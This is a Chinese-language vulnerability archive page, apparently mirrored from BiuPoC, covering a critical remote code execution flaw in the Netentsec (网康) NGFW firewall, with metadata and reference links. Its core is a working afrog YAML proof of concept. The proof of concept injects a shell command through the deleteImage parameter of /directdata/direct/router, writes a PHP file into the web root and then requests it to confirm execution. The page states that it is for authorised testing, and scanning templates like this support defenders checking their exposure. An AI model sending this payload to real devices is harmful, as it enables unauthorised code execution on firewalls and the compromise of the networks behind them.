---
title: 'netentsec-ngfw-rce: Netentsec Ngfw RCE'
cve: ''
severity: 高危
type: ''
vendor: 网康
product: Netentsec Ngfw
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ngfw-rce.yaml
biupoc_url: https://poc.biu.life/ti/4OpWHAtvYGffYc9eXg3tGetNFDFZIx8fQioSuzSN7iZj2KNPPVgFRual5ocsJUznp6VqLrea
references:
- https://github.com/emadshanab/goby-poc/blob/main/NETENTSEC(WangKang)-firewall-NS-NGFW-RCE.json
- https://github.com/emadshanab/goby-poc6/blob/master/WangKang-Next-generation-firewall-router-RCE.json
- https://zhuanlan.zhihu.com/p/608955021
- https://juejin.cn/post/6978121335000006692
- https://github.com/emadshanab/Goby-POC4/blob/main/WangKang_Next_generation_firewall_router_RCE.go
- https://vuldb.com/vuln/255301
- https://cve.imfht.com/poc_detail/dc67c7c1bb85c476e467ca1dd88ffe96fdc1d785
- https://github.com/chaitin/xray/issues/1568
---

# netentsec-ngfw-rce: Netentsec Ngfw RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4OpWHAtvYGffYc9eXg3tGetNFDFZIx8fQioSuzSN7iZj2KNPPVgFRual5ocsJUznp6VqLrea) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netentsec Ngfw
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netentsec Ngfw RCE

## PoC

```yaml
id: netentsec-ngfw-rce

info:
  name: Netentsec Ngfw RCE
  author: YekkoY
  severity: critical
  verified: true
  description: |-
    Netentsec Ngfw RCE
  tags: netentsec,rce,网康,firewall
  created: 2025/03/19

set:
  r2: randomLowercase(10)
rules:
  r0:
    request:
      method: POST
      path: /directdata/direct/router
      body: |
        {"action":"SSLVPN_Resource","method":"deleteImage","data":[{"data":["/var/www/html/d.txt;echo '<?php echo md5({{r2}});unlink(__FILE__);?>' >/var/www/html/{{r2}}.php"]}],"type":"rpc","tid":17}
    expression: response.status == 200 && response.body.bcontains(b"SSLVPN_Resource") && response.body.bcontains(b"\"result\":{\"success\":true}")
  r1:
    request:
      method: GET
      path: /{{r2}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(r2)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_netentsec-ngfw-rce-netentsec-ngfw-rce.yaml`](../../pocs/2025/2025_netentsec-ngfw-rce-netentsec-ngfw-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ngfw-rce.yaml
- https://github.com/emadshanab/goby-poc/blob/main/NETENTSEC(WangKang)-firewall-NS-NGFW-RCE.json
- https://github.com/emadshanab/goby-poc6/blob/master/WangKang-Next-generation-firewall-router-RCE.json
- https://zhuanlan.zhihu.com/p/608955021
- https://juejin.cn/post/6978121335000006692
- https://github.com/emadshanab/Goby-POC4/blob/main/WangKang_Next_generation_firewall_router_RCE.go
- https://vuldb.com/vuln/255301
- https://cve.imfht.com/poc_detail/dc67c7c1bb85c476e467ca1dd88ffe96fdc1d785
- https://github.com/chaitin/xray/issues/1568
